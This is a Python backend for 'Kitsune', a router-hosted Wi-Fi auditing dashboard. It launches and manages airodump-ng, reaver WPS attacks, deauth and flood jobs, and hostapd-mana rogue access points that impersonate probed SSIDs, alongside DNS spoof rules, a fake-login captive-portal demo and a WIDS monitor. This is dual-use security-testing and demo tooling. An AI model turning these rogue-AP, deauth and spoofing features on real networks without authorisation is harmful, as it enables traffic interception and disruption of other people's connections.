#!/usr/bin/env python3
"""
================================================================================
 Kitsune dashboard — server.py
================================================================================
Backend for the R8000 wireless-auditing dashboard. Built on the Python
*standard library only* (no Flask, no pip) because Flask/pip aren't
packaged for this OpenWrt target — everything here is a module that ships
with python3 itself.

WHAT THIS FILE DOES, IN PLAIN TERMS:
  1. Starts a small web server (http.server.ThreadingHTTPServer) that
     serves the static frontend (the HTML/CSS/JS in www/) AND answers
     JSON API calls from that frontend's JavaScript.
  2. Keeps track of long-running external tools (airodump-ng, tcpdump,
     reaver) as "jobs" — each job is just a subprocess.Popen we can
     start, check on, and kill. We never reimplement what those tools
     do; we just launch them and manage their lifecycle.
  3. Writes everything those tools produce (captures, logs) to disk so
     the frontend can list/show them later.

HOW TO RUN IT:
  On the router:  python3 /root/kitsune-dashboard/server.py
  Then from any machine on the same network: http://<router-ip>:8080/

CONFIGURATION:
  See the CONFIG dict right below the imports. The one thing you WILL
  need to check/change is MONITOR_IFACE — the interface name your Alfa
  shows up as. Run `iw dev` on the router to find it (something like
  wlan2 or wlx<mac>, NOT wlan0/wlan1 — those are the router's own
  BCM43602 radios, which don't support monitor mode at all).
================================================================================
"""

import base64
import csv
import hashlib
import hmac
import http.server
import io
import json
import os
import re
import secrets
import shlex
import signal
import subprocess
import threading
import time
import urllib.parse
import urllib.request
import zipfile
from datetime import datetime

# "Whose device is this" lookup (MAC-prefix -> manufacturer name), shared
# with wids_monitor.py so both scripts agree on the same vendor list
# instead of keeping two copies that could drift apart.
from oui_vendors import lookup_vendor

# Pure-stdlib QR generator (no pip packages on the router) -- used to
# draw the "scan to join this WiFi" code on the dashboard.
import qr

# ------------------------------------------------------------------------
# CONFIG — the handful of things you're likely to need to tweak
# ------------------------------------------------------------------------
CONFIG = {
    # Port the dashboard web server listens on.
    "PORT": 8080,

    # Interface name for the Alfa AWUS036ACH once it's in monitor mode.
    # Find this with `iw dev` on the router — it will NOT be wlan0/wlan1.
    # Common shapes: wlan2, wlx<mac-address-with-no-colons>.
    "MONITOR_IFACE": "mon0",  # fallback only -- see ensure_monitor_iface()

    # The dashboard's CODE (this file, the www/ frontend) lives on
    # internal NAND — small, stable, and doesn't depend on USB being
    # happy at boot. Anything that GROWS (captures, logs) lives on the
    # mSATA instead, mounted separately at /mnt/data (NOT as extroot —
    # root stays on NAND so a future USB/driver problem can only take
    # out WiFi, not the whole box).
    "BASE_DIR": "/root/kitsune-dashboard",
    "DATA_DIR": "/mnt/data/kitsune-dashboard",
    # The actual mountpoint DATA_DIR lives under. We check THIS path for
    # os.path.ismount(), not DATA_DIR itself — ismount() only returns
    # true for the exact mount root, and DATA_DIR is a subdirectory one
    # level inside it, so checking DATA_DIR directly always reports
    # "not mounted" even when the mSATA is mounted correctly.
    "DATA_MOUNT": "/mnt/data",

    # Every radio that can flip between being a local AP and being a
    # WiFi-uplink STA (client), and the uci names uplink-setup.sh gave
    # each half of that pair. Each radio gets its OWN logical network
    # interface for its STA role (so radio0 and radio1 can never fight
    # over the same one) -- "network" below is that interface's name.
    "RADIOS": {
        "radio0": {
            "ap_section": "default_radio0",   # the "test_net" AP
            "sta_section": "radio0_sta",
            "network": "wwan0",
        },
        "radio1": {
            "ap_section": "default_radio1",   # the "test_net_5g" AP
            "sta_section": "uplink_sta",
            "network": "wwan",
        },
    },

    # A URL that returns a bare HTTP 204 with no body when there's a
    # real, unrestricted path to the internet. If a captive portal is
    # in the way, it intercepts this request instead (redirect, or a
    # login page body) -- same trick Android/Chrome use to detect one.
    "PORTAL_CHECK_URL": "http://connectivitycheck.gstatic.com/generate_204",

    # Front-panel LED names (from `ls /sys/class/leds/`) this dashboard
    # drives directly, for the "fun, not strictly necessary" LED
    # feedback feature. Deliberately NOT using 2ghz/5ghz-1/5ghz-2 or
    # the Alfa's own rtw88-1-1:1.0 -- the Alfa already has a
    # driver-controlled activity light (phy3tpt trigger) that covers
    # recon/capture/wps/mana for free since they all share that one
    # radio, and which of radio0/radio1 is actually which band is
    # still an open question (see the rooting notes) -- wiring a
    # band-labeled LED to the wrong radio would just lie on stage.
    "LEDS": {
        "wps_running": "bcm53xx:white:wps",       # on while reaver is running
        "activity": "bcm53xx:white:wireless",     # on while recon or capture is running
        "mana_running": "bcm53xx:amber:wan",      # on while hostapd-mana is running
        "capture_alert": "bcm53xx:amber:power",   # brief flash when a capture finishes
    },
}

CAPTURES_DIR = os.path.join(CONFIG["DATA_DIR"], "captures")
LOGS_DIR = os.path.join(CONFIG["DATA_DIR"], "logs")
WWW_DIR = os.path.join(CONFIG["BASE_DIR"], "www")

# Where the generated session-report zips (see "SESSION EXPORT" below)
# get written, and where the login credentials (see "DASHBOARD LOGIN"
# below) are stored. Both live on the mSATA with everything else that
# GROWS or needs to SURVIVE a redeploy of this script -- redeploying
# server.py during development must never reset your password or wipe
# an export you haven't downloaded yet.
EXPORTS_DIR = os.path.join(CONFIG["DATA_DIR"], "exports")
AUTH_FILE = os.path.join(CONFIG["DATA_DIR"], "auth.json")

# ------------------------------------------------------------------
# Captive portal (opennds) splash switching.
#
# opennds picks which splash page to show via a "ThemeSpec" shell
# script named in uci (opennds.@opennds[0].themespec_path). We keep a
# few ready-made scripts in OPENNDS_THEME_DIR and let the Captive Portal
# tab switch between them -- "apply" just points themespec_path at the
# chosen one and restarts opennds.
#
# PORTALS maps each ThemeSpec script's filename to a friendly name and
# description for the dashboard. Only entries whose script actually
# exists on disk are offered, so this list can safely name scripts that
# haven't been copied to a given box yet.
# ------------------------------------------------------------------
OPENNDS_THEME_DIR = "/usr/lib/opennds"
PORTALS = {
    "theme_kitsune.sh": {
        "name": "Kitsune (branded)",
        "description": "The branded Kitsune splash -- click-to-continue, demo-network styling.",
    },
    "theme_welcome.sh": {
        "name": "Guest WiFi welcome",
        "description": "Neutral coffee-shop-style guest portal: welcome + terms, click to connect. Looks unremarkable.",
    },
    "theme_securitydemo.sh": {
        "name": "Security awareness demo",
        "description": "Openly educational -- 'you joined a rogue AP', explains the risk. Captures nothing. Best for talks.",
    },
    "theme_fakelogin.sh": {
        "name": "Fake-login demo",
        "description": "Looks like a WiFi sign-in (dummy fields); on submit it reveals the lesson. Impersonates no one, stores/sends nothing.",
    },
}

# Wall-clock time the dashboard process started, so the session
# scoreboard can show how long it's been running.
DASHBOARD_START = time.time()

# A MAC address, strictly AA:BB:CC:DD:EE:FF shaped. Used to validate
# BSSID/client fields on /api/deauth/start BEFORE they ever touch a
# shell command -- rejecting anything that isn't MAC-shaped outright
# is a much safer guardrail than trusting quoting alone to keep a
# weird input from breaking out of the generated script.
MAC_RE = re.compile(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")

# Mana SSID Pool + Filters: where the whitelist of SSIDs to impersonate
# and the MAC allow/deny lists get saved. Same DATA_DIR reasoning as
# EXPORTS_DIR/AUTH_FILE above -- these need to survive a redeploy.
MANA_SSID_POOL_FILE = os.path.join(CONFIG["DATA_DIR"], "mana", "ssid_pool.txt")
MANA_ACCEPT_FILE = os.path.join(CONFIG["DATA_DIR"], "mana", "accept_macs.txt")
MANA_DENY_FILE = os.path.join(CONFIG["DATA_DIR"], "mana", "deny_macs.txt")
MANA_FILTERS_FILE = os.path.join(CONFIG["DATA_DIR"], "mana", "filters.json")

# WIDS (Wireless Intrusion Detection): wids_monitor.py is a standalone
# script (deployed next to server.py, not imported by it -- see its
# own docstring) that server.py launches as a background job, same as
# recon/capture/wps/mana. KNOWN_NETWORKS_FILE is the "networks I trust"
# baseline the dashboard lets you maintain; the monitor script diffs
# every Recon scan against it to flag an unrecognized BSSID claiming
# a known SSID (evil twin) or a known network's encryption weakening.
WIDS_MONITOR_SCRIPT = os.path.join(CONFIG["BASE_DIR"], "wids_monitor.py")
# Our own dependency-free 802.11 flooder (mdk4 isn't in the feed), used
# for the KTO tab's beacon and auth flood modes.
FLOOD_TOOL_SCRIPT = os.path.join(CONFIG["BASE_DIR"], "flood_tool.py")
KNOWN_NETWORKS_FILE = os.path.join(CONFIG["DATA_DIR"], "wids", "known_networks.json")
# CSA detection has its own tab: its events go to their own log, and the
# simple/corroborated mode is stored in its own file (the monitor re-reads
# it every window so the toggle takes effect live).
CSA_LOG = os.path.join(LOGS_DIR, "csa.log")
CSA_MODE_FILE = os.path.join(CONFIG["DATA_DIR"], "wids", "csa_mode")

# "Seen before" device history: unlike KNOWN_NETWORKS_FILE above (a
# manually-curated allowlist for WIDS), this one is built up
# automatically -- every AP Recon ever sees gets a first-seen/
# last-seen/times-seen entry, so a network that keeps reappearing
# throughout the day (a rogue AP that isn't always on, or someone's
# phone hotspot that keeps popping up in different rooms) stands out
# even if it isn't visible in the CURRENT scan.
RECON_HISTORY_FILE = os.path.join(CONFIG["DATA_DIR"], "recon_history.json")

# Alfa power switch: a plain sentinel file -- its mere EXISTENCE means
# "the Alfa is turned off", nothing is read out of its contents. Using
# a file (not an in-memory flag) means the off state survives a
# dashboard restart -- if you turned the Alfa off before putting the
# box away, it should still be off the next time server.py starts.
ALFA_DISABLED_FLAG = os.path.join(CONFIG["DATA_DIR"], "alfa_disabled.flag")

# Every background job that actually grabs an interface off the Alfa's
# phy (recon/capture/deauth/wps/mana/wids/locate -- NOT mana_dns, which
# is just dnsmasq listening on mana0's IP, it doesn't touch the radio
# itself). Used by set_alfa_power() below to refuse turning the Alfa
# off out from under a job that's actively using it.
ALFA_DEPENDENT_JOBS = ("recon", "capture", "deauth", "kto", "wps", "mana", "wids", "locate")

# Safety check: refuse to start if DATA_DIR isn't an actual mountpoint.
# Without this, a missing/failed mount would silently fall back to
# writing captures onto the tiny internal NAND overlay instead of the
# mSATA — exactly the mistake that filled the overlay earlier. Better
# to fail loudly here than quietly repeat that.
if not os.path.ismount(CONFIG["DATA_MOUNT"]):
    raise SystemExit(
        f"ERROR: {CONFIG['DATA_MOUNT']} is not currently a mounted filesystem.\n"
        f"Refusing to start — writing captures/logs here right now would land\n"
        f"on internal NAND instead of the mSATA. Check 'df -h {CONFIG['DATA_MOUNT']}'\n"
        f"before retrying."
    )

os.makedirs(CAPTURES_DIR, exist_ok=True)
os.makedirs(LOGS_DIR, exist_ok=True)
os.makedirs(EXPORTS_DIR, exist_ok=True)

# ------------------------------------------------------------------------
# JOB MANAGER
# ------------------------------------------------------------------------
# Each "job" is one long-running external process (airodump-ng, tcpdump,
# or reaver) we started and might need to stop later. Multiple HTTP
# requests could land at once (someone double-clicks Start), so we guard
# this dict with a lock so two threads never fight over the same
# subprocess.
#
# jobs looks like:
#   {"recon": {"proc": <Popen>, "started": <ts>, "logfile": "...", "cmd": [...]}, ...}
jobs = {}
jobs_lock = threading.Lock()


def start_job(name, cmd, logfile_path):
    """
    Launch `cmd` (an argv list, e.g. ["tcpdump", "-i", "wlan2"]) as a
    background subprocess tagged under `name` ("recon"/"capture"/"wps").
    stdout+stderr go into logfile_path so the dashboard can show what the
    tool is actually doing.

    Returns (True, message) on success, (False, message) if that job is
    already running — we don't want two airodump-ng processes stepping
    on the same radio at once.
    """
    with jobs_lock:
        existing = jobs.get(name)
        # poll() returns None while still running, an exit code once
        # finished — so this checks "genuinely still alive right now".
        if existing and existing["proc"].poll() is None:
            return False, f"{name} is already running (pid {existing['proc'].pid})"

        logfile = open(logfile_path, "wb")  # truncate -- fresh log per job run, not appended forever
        logfile.write(
            f"\n--- started {datetime.now().isoformat()} ---\ncmd: {' '.join(cmd)}\n".encode()
        )
        logfile.flush()

        # start_new_session=True puts the child in its own process
        # group, so when we stop it later we can signal the whole group
        # (the tool plus any helper processes it spawns) instead of
        # just the one PID we got back.
        proc = subprocess.Popen(
            cmd,
            stdout=logfile,
            stderr=subprocess.STDOUT,
            start_new_session=True,
        )
        jobs[name] = {
            "proc": proc,
            "started": time.time(),
            "logfile": logfile_path,
            "cmd": cmd,
        }
        return True, f"{name} started (pid {proc.pid})"


def stop_job(name):
    """
    Stop a running job by name. Sends SIGTERM to the whole process group
    (so airodump-ng's child helpers, if any, die too), waits briefly for
    a clean exit, and escalates to SIGKILL if it's still alive after
    that.
    """
    with jobs_lock:
        existing = jobs.get(name)
        if not existing or existing["proc"].poll() is not None:
            return False, f"{name} is not running"

        pid = existing["proc"].pid
        try:
            os.killpg(pid, signal.SIGTERM)  # negative-implied: whole group
        except ProcessLookupError:
            pass  # already dead somehow — nothing to do

        try:
            existing["proc"].wait(timeout=5)
        except subprocess.TimeoutExpired:
            try:
                os.killpg(pid, signal.SIGKILL)
            except ProcessLookupError:
                pass

        return True, f"{name} stopped"


def job_status(name):
    """Small dict describing whether `name` is running and since when."""
    with jobs_lock:
        existing = jobs.get(name)
        if not existing:
            return {"running": False}
        running = existing["proc"].poll() is None
        return {
            "running": running,
            "pid": existing["proc"].pid if running else None,
            "started": existing["started"],
            "cmd": existing["cmd"],
        }


# ------------------------------------------------------------------------
# SYSTEM STATUS HELPERS
# ------------------------------------------------------------------------
def run_quiet(cmd):
    """
    Run a short-lived command and return its stdout as text (or an error
    string). For quick status checks (iw dev, df -h, uptime) — NOT for
    the long-running jobs above, which go through start_job() instead.
    """
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
        return result.stdout.strip()
    except Exception as e:
        return f"error: {e}"


def run_checked(cmd, timeout=20):
    """
    Like run_quiet() above, but for a command where it actually matters
    whether it worked -- "uci commit", "wifi reload", "ifup" -- not just
    a quick status read. run_quiet() swallows a failure or a timeout
    into a plain string that nothing ever checks, which is exactly how
    a radio-role or AP-settings change can silently do nothing on the
    real hardware while still telling the dashboard "done".

    Returns (True, stdout) if the command ran and exited with code 0.
    Returns (False, <reason>) if it errored, timed out, or wasn't found,
    so the caller can hand that reason straight back to the dashboard
    instead of reporting success it never confirmed.

    The longer default timeout (vs. run_quiet()'s 5 seconds) matters
    specifically for "wifi reload" on this router: `uci show wireless`
    lists NINE physical radio sections (radio0 through radio8) -- most
    of them stale duplicate entries OpenWrt's auto-detection left
    behind from the Alfa adapter being unplugged/replugged over time.
    `wifi reload` walks every one of those sections on every call,
    which can genuinely take longer than 5 seconds to finish.
    """
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        return False, f"'{' '.join(cmd)}' took longer than {timeout}s and was killed"
    except Exception as e:
        return False, f"'{' '.join(cmd)}' failed to run: {e}"
    if result.returncode != 0:
        return False, (result.stderr.strip() or f"'{' '.join(cmd)}' exited with code {result.returncode}")
    return True, result.stdout.strip()


# ------------------------------------------------------------------------
# FRONT-PANEL LEDS
# ------------------------------------------------------------------------
# Talks to the LEDs directly over sysfs (/sys/class/leds/<name>/...) --
# no extra package needed, this interface is just part of the kernel.
# Purely cosmetic: every call here is wrapped so a missing LED, a
# renamed one, or any sysfs hiccup just does nothing instead of
# crashing a request over something this unimportant.

def set_led(name, on):
    """
    Forces one LED to a steady on/off state. Writes "none" to its
    trigger file first -- an LED still assigned a kernel trigger
    (netdev, timer, etc.) ignores manual brightness writes, since the
    trigger is the thing actually driving it, so we have to disown
    that first for our own write to actually stick.
    """
    base = f"/sys/class/leds/{name}"
    if not os.path.isdir(base):
        return
    try:
        with open(os.path.join(base, "trigger"), "w") as f:
            f.write("none")
    except OSError:
        pass
    try:
        with open(os.path.join(base, "brightness"), "w") as f:
            f.write("1" if on else "0")
    except OSError:
        pass


def flash_led(name, seconds=2):
    """
    Turns an LED on, then schedules it back off after `seconds` on its
    own background thread -- for a momentary "something just happened"
    blink (see /api/capture/stop) rather than a steady state. Runs on
    a thread so the HTTP response isn't held open waiting on a sleep().
    """
    set_led(name, True)

    def _off_after():
        time.sleep(seconds)
        set_led(name, False)

    threading.Thread(target=_off_after, daemon=True).start()


def sync_leds():
    """
    Recomputes every steady-state LED from CURRENT reality (job
    statuses) and writes all of them -- rather than toggling an LED at
    each individual start/stop call site, which could leave one stuck
    on forever if a job ever dies some other way (crash, OOM-kill, a
    dropped SSH session) without going through stop_job(). Same
    recompute-don't-track philosophy as ensure_monitor_iface()/
    ensure_mana_iface() above: always derived fresh, never just
    incremented. Called on a loop from a background thread started in
    __main__ below.
    """
    set_led(CONFIG["LEDS"]["wps_running"], job_status("wps")["running"])
    set_led(CONFIG["LEDS"]["mana_running"], job_status("mana")["running"])
    set_led(
        CONFIG["LEDS"]["activity"],
        job_status("recon")["running"]
        or job_status("capture")["running"]
        or job_status("deauth")["running"]
        or job_status("wids")["running"]
        or job_status("locate")["running"],
    )


def _led_sync_loop():
    while True:
        try:
            sync_leds()
        except Exception:
            pass  # cosmetic -- never let a sysfs hiccup kill this loop
        time.sleep(3)



_iface_cache = {"value": "(not checked yet)", "ts": 0, "checking": False}
_iface_cache_lock = threading.Lock()


def _refresh_iface_cache():
    result = run_quiet(["iw", "dev"])
    with _iface_cache_lock:
        _iface_cache["value"] = result
        _iface_cache["ts"] = time.time()
        _iface_cache["checking"] = False


def get_cached_interfaces():
    with _iface_cache_lock:
        already_checking = _iface_cache["checking"]
        if not already_checking:
            _iface_cache["checking"] = True
            threading.Thread(target=_refresh_iface_cache, daemon=True).start()
        age = time.time() - _iface_cache["ts"] if _iface_cache["ts"] else None
        value = _iface_cache["value"]

    if age is not None and age > 10:
        note = f"\n\n[stale: last good check {int(age)}s ago"
        note += " -- a check is currently stuck]" if already_checking else "]"
        value += note
    return value


ALFA_DRIVER_NAME = "rtw88_8812au"  # ACH (RTL8812AU), the adapter bought for this build


def find_alfa_phy():
    """Return the phyN name whose driver matches ALFA_DRIVER_NAME, or None."""
    base = "/sys/class/ieee80211"
    if not os.path.isdir(base):
        return None
    for phy in os.listdir(base):
        driver_link = os.path.join(base, phy, "device", "driver")
        try:
            driver_path = os.path.realpath(driver_link)
        except OSError:
            continue
        if os.path.basename(driver_path) == ALFA_DRIVER_NAME:
            return phy
    return None


def is_alfa_disabled():
    """
    True if the Uplink tab's Alfa power switch is currently set to
    Off. Just checks whether ALFA_DISABLED_FLAG exists -- see that
    constant's comment for why a sentinel file instead of an
    in-memory flag.
    """
    return os.path.exists(ALFA_DISABLED_FLAG)


def ensure_monitor_iface():
    """
    Returns a working monitor-mode interface name, creating it if
    needed. Returns None if the Alfa isn't plugged in / bound right
    now, OR if it's been deliberately turned off from the Uplink tab
    -- either way, callers already treat None as "no Alfa available",
    which is exactly the right behavior for both cases.
    """
    if is_alfa_disabled():
        return None

    if os.path.isdir("/sys/class/net/mon0"):
        return "mon0"

    phy = find_alfa_phy()
    if not phy:
        return None

    run_quiet(["iw", "phy", phy, "interface", "add", "mon0", "type", "monitor"])
    run_quiet(["ip", "link", "set", "mon0", "up"])

    if os.path.isdir("/sys/class/net/mon0"):
        return "mon0"
    return None



def tail_lines(path, n=200, max_bytes=524288):
    """
    Returns up to the last `n` lines of a file, reading at most the
    last `max_bytes` off disk -- never the whole file. 512KB is far
    more than 200 lines need even with long escape-coded lines, and
    keeping it bounded is the whole point: a log that's grown huge
    must not be able to balloon this process's memory just to show
    its tail.
    """
    file_size = os.path.getsize(path)
    read_size = min(file_size, max_bytes)
    with open(path, "rb") as f:
        f.seek(file_size - read_size)
        chunk = f.read(read_size)
    lines = chunk.decode(errors="replace").splitlines(keepends=True)
    if read_size < file_size and lines:
        # We seeked into the middle of the file, so the first line in
        # our chunk is probably a partial line -- drop it.
        lines = lines[1:]
    return lines[-n:]


# Tracks the dnsmasq config path mana_dns was last started with, so the
# Reload-config button and the Active-rules panel don't need the path
# re-sent every time -- they just reuse whatever's already running.
_mana_dns_conf_path = "/mnt/data/kitsune-dashboard/dnsmasq/dnsmasq-mana-sample.conf"

# Same idea, but for hostapd-mana's OWN config -- /api/mana/reload needs
# to know which conf to restart with, and /api/mana/probed needs to know
# which conf's mana_outfile= line to read. Set for real in /api/mana/start.
_mana_conf_path = "/mnt/data/approot/etc/hostapd-mana/mana-sample.conf"


def ensure_mana_iface():
    """
    Make sure a dedicated AP-mode interface (mana0) exists on the Alfa,
    separate from the dashboard's own monitor-mode mon0 (used by
    Recon/Capture/WPS via ensure_monitor_iface()). Returns "mana0", or
    None if the Alfa isn't present at all.

    Reuses find_alfa_phy()'s driver-name lookup rather than a hardcoded
    phy index, since phy numbering shifts across replugs/reboots -- same
    reasoning as the existing monitor-mode setup. Also returns None if
    the Alfa's power switch is off -- same reasoning as
    ensure_monitor_iface() above.
    """
    if is_alfa_disabled():
        return None

    phy = find_alfa_phy()
    if phy is None:
        return None

    # If mana0 is already there (e.g. a previous run didn't get torn
    # down cleanly and we're being asked to start again), just reuse it
    # instead of erroring out on "interface already exists".
    existing = run_quiet(["iw", "dev"])
    if "mana0" not in existing:
        run_quiet(["iw", "phy", phy, "interface", "add", "mana0", "type", "__ap"])
    run_quiet(["ip", "link", "set", "mana0", "up"])

    # Give mana0 its own IP so dnsmasq (DHCP/DNS, see the DNS tab) has a
    # gateway/DNS-server address to hand clients. Checked first so
    # re-running this doesn't error on "RTNETLINK answers: File exists"
    # for an address that's already set.
    existing_addrs = run_quiet(["ip", "addr", "show", "mana0"])
    if "192.168.73.1/24" not in existing_addrs:
        run_quiet(["ip", "addr", "add", "192.168.73.1/24", "dev", "mana0"])

    return "mana0"


def set_alfa_power(turn_on):
    """
    Flips the Alfa's software power switch (the Uplink tab's "Alfa
    radio" control). This is separate from the radio0/radio1
    off/AP/STA roles elsewhere on this tab -- the Alfa isn't part of
    that uplink system at all, it's the one dedicated attack/monitor
    radio that Recon/Capture/WPS/Mana/WIDS/Locate all share.

    Turning ON just clears the flag file -- ensure_monitor_iface()/
    ensure_mana_iface() go back to creating whatever interface a job
    actually needs, same as they always have.

    Turning OFF:
      1. Refuses if anything in ALFA_DEPENDENT_JOBS is still running
         -- there's no safe way to yank the interface out from under
         a live airodump-ng/hostapd-mana/etc. process, so this just
         asks you to stop it first instead of guessing.
      2. Deletes whichever interface(s) currently exist on the Alfa's
         phy (mon0 and/or mana0) with `iw dev <ifname> del` -- this is
         as close to "off" as a USB adapter with no hardware kill
         switch of its own gets.
      3. Writes the flag file, so ensure_monitor_iface()/
         ensure_mana_iface() refuse to recreate either interface
         again until this is called with turn_on=True.
    """
    if turn_on:
        if os.path.exists(ALFA_DISABLED_FLAG):
            os.remove(ALFA_DISABLED_FLAG)
        return True, "Alfa radio turned on."

    still_running = [name for name in ALFA_DEPENDENT_JOBS if job_status(name)["running"]]
    if still_running:
        jobs_text = ", ".join(still_running)
        return False, f"Stop {jobs_text} first -- still using the Alfa radio."

    for ifname in ("mon0", "mana0"):
        if os.path.isdir(f"/sys/class/net/{ifname}"):
            run_quiet(["iw", "dev", ifname, "del"])

    os.makedirs(os.path.dirname(ALFA_DISABLED_FLAG), exist_ok=True)
    with open(ALFA_DISABLED_FLAG, "w") as f:
        f.write("off\n")

    return True, "Alfa radio turned off."


def parse_mana_dns_rules(conf_path):
    """
    Parse active DNS spoof rules (address=/domain/ip lines) out of a
    dnsmasq config file, skipping comments/blank lines. Backs the DNS
    tab's read-only "Active spoof rules" panel -- parsing the file for
    DISPLAY, rather than a dashboard field that WRITES new rules into
    it, is the deliberate line: rules only ever change by editing the
    file yourself.
    """
    rules = []
    if not os.path.exists(conf_path):
        return rules
    with open(conf_path, "r", errors="replace") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            if line.startswith("address=/"):
                # dnsmasq's own syntax: address=/domain/ip
                parts = line[len("address="):].split("/")
                # parts[0] is "" (leading slash), then domain, then ip
                if len(parts) >= 3 and parts[1] and parts[2]:
                    rules.append({"domain": parts[1], "ip": parts[2]})
    return rules


def get_mana_outfile_path(conf_path):
    """
    Reads whichever hostapd-mana config is currently active and pulls
    out its mana_outfile= value. The dashboard never sets this itself --
    it just reads whatever path the .conf file already names, the same
    approach parse_mana_dns_rules() takes for dnsmasq's config above.
    Returns None if the config doesn't set mana_outfile= (or doesn't
    exist) -- the probed-clients table then just stays empty instead of
    erroring.
    """
    if not conf_path or not os.path.exists(conf_path):
        return None
    with open(conf_path, "r", errors="replace") as f:
        for line in f:
            line = line.strip()
            if line.startswith("mana_outfile="):
                return line[len("mana_outfile="):].strip()
    return None


def parse_mana_probed(outfile_path, max_lines=500):
    """
    Parses hostapd-mana's own probe-tracking log (the file its
    mana_outfile= setting points at). Format confirmed against the
    hostapd-mana project's own wiki -- comma+space separated, one line
    per probe/connection event:
        <MAC>, <SSID>, <Random MAC? 1 or 0>[, <TAXONOMY>]
    (TAXONOMY only shows up if track_sta_max_num/track_sta_max_age are
    set in the mana config -- we don't assume it's there.)

    Reuses tail_lines() (same helper the Logs tab uses) to cap how much
    we ever read -- a long demo day could otherwise grow this file into
    something slow to re-parse on every 3-second poll from the Mana tab.

    Returns one entry per UNIQUE (mac, ssid) pair actually seen, not
    one per raw log line -- the file is an append-log, so the same
    device re-probing the same SSID would otherwise show up over and
    over in what's supposed to be a "who's probing for what" table.
    """
    if not outfile_path or not os.path.exists(outfile_path):
        return []

    seen = {}  # (mac, ssid) -> dict; Python dicts keep insertion order
    for line in tail_lines(outfile_path, n=max_lines):
        parts = [p.strip() for p in line.strip().split(",")]
        if len(parts) < 3:
            continue  # short/malformed line -- skip rather than crash
        mac, ssid, random_flag = parts[0], parts[1], parts[2]
        if not mac or not ssid:
            continue
        seen[(mac, ssid)] = {
            "mac": mac,
            "ssid": ssid,
            "random_mac": random_flag == "1",
        }
    return list(seen.values())


# ============================================================
# MANA SSID POOL + CLIENT FILTERS
# ============================================================
# hostapd-mana's default behaviour is "respond to every probed SSID
# from every device" -- the SSID Pool and Filters below let that be
# SCOPED instead: an "SSID Pool" (a curated whitelist of SSIDs to
# impersonate, instead of literally everything) and "Filters"
# (allow/deny specific client MACs). Both options are confirmed from
# hostapd-mana's own wiki -- not guessed:
#   mana_ssid_filter_file=<path>   -- whitelist of SSIDs, one per line
#   mana_macacl=1                  -- extends the normal hostapd MAC
#                                      ACL so DENIED macs get no probe
#                                      responses at all, not just no
#                                      association
#   macaddr_acl=0/1 + accept_mac_file/deny_mac_file -- hostapd's own
#                                      standard MAC allow/deny lists
# (MANA_SSID_POOL_FILE / MANA_ACCEPT_FILE / MANA_DENY_FILE / MANA_FILTERS_FILE
# are defined up near EXPORTS_DIR/AUTH_FILE/MAC_RE, alongside the other
# "where saved state lives on disk" constants.)


def read_list_file(path):
    """One entry per line, blank lines dropped -- shared by the SSID
    pool file and both MAC list files."""
    if not os.path.exists(path):
        return []
    with open(path) as f:
        return [line.strip() for line in f if line.strip()]


def write_list_file(path, items):
    """Overwrites a list file with one entry per line, deduped while
    keeping the original order (dict.fromkeys is just a tidy way to
    dedupe without needing to sort)."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as f:
        for item in dict.fromkeys(items):  # dedupe, preserve order
            f.write(item + "\n")


def load_mana_filters():
    """{"mode": "off"|"allow"|"deny", "macs": [...]}. "off" means no
    MAC filtering at all -- mana behaves exactly like it did before
    this feature existed. "allow" = only these MACs get probe
    responses; "deny" = everyone EXCEPT these MACs does."""
    if not os.path.exists(MANA_FILTERS_FILE):
        return {"mode": "off", "macs": []}
    try:
        with open(MANA_FILTERS_FILE) as f:
            data = json.load(f)
    except (OSError, ValueError):
        return {"mode": "off", "macs": []}  # corrupt/missing -- fail safe to "off", not crash
    data.setdefault("mode", "off")
    data.setdefault("macs", [])
    return data


def save_mana_filters(data):
    os.makedirs(os.path.dirname(MANA_FILTERS_FILE), exist_ok=True)
    with open(MANA_FILTERS_FILE, "w") as f:
        json.dump(data, f)


def _set_conf_directive(lines, key, value):
    """
    Given a hostapd-style conf file as a list of lines, returns a new
    list with `key=value` set -- replacing an existing active `key=...`
    line if there is one, or appending a fresh one if not. A
    commented-out line (# key=...) is left alone untouched; we only
    ever touch a LIVE directive, never uncomment someone else's notes.
    Pass value=None to REMOVE the directive entirely instead -- used
    when a pool/filter feature is toggled off, so hostapd-mana falls
    back to its own built-in default (respond to everything) instead
    of being pointed at a file that's now empty.
    """
    prefix = key + "="
    out = [l for l in lines if not l.strip().startswith(prefix)]
    if value is not None:
        out.append(f"{key}={value}")
    return out


def apply_mana_directives(conf_path):
    """
    Rewrites the LIVE hostapd-mana conf so its SSID-pool and MAC-filter
    directives match whatever's currently saved on the dashboard (the
    pool file / filters.json) -- called right before every mana start
    or reload. This is the ONLY place those directives get written;
    everything else in the conf (ssid, channel, wpa settings, the
    mana_outfile= line, etc.) is left exactly as it was.
    """
    if not os.path.exists(conf_path):
        return  # /api/mana/start already 400s on a missing conf before this is ever called
    with open(conf_path) as f:
        lines = [line.rstrip("\n") for line in f.readlines()]

    pool = read_list_file(MANA_SSID_POOL_FILE)
    lines = _set_conf_directive(lines, "mana_ssid_filter_file", MANA_SSID_POOL_FILE if pool else None)

    filters = load_mana_filters()
    mode = filters["mode"]
    if mode == "allow":
        write_list_file(MANA_ACCEPT_FILE, filters["macs"])
        lines = _set_conf_directive(lines, "macaddr_acl", "1")  # 1 = deny unless in accept list
        lines = _set_conf_directive(lines, "accept_mac_file", MANA_ACCEPT_FILE)
        lines = _set_conf_directive(lines, "deny_mac_file", None)
        lines = _set_conf_directive(lines, "mana_macacl", "1")
    elif mode == "deny":
        write_list_file(MANA_DENY_FILE, filters["macs"])
        lines = _set_conf_directive(lines, "macaddr_acl", "0")  # 0 = accept unless in deny list
        lines = _set_conf_directive(lines, "deny_mac_file", MANA_DENY_FILE)
        lines = _set_conf_directive(lines, "accept_mac_file", None)
        lines = _set_conf_directive(lines, "mana_macacl", "1")
    else:  # "off"
        lines = _set_conf_directive(lines, "macaddr_acl", None)
        lines = _set_conf_directive(lines, "accept_mac_file", None)
        lines = _set_conf_directive(lines, "deny_mac_file", None)
        lines = _set_conf_directive(lines, "mana_macacl", None)

    with open(conf_path, "w") as f:
        f.write("\n".join(lines) + "\n")


# ============================================================
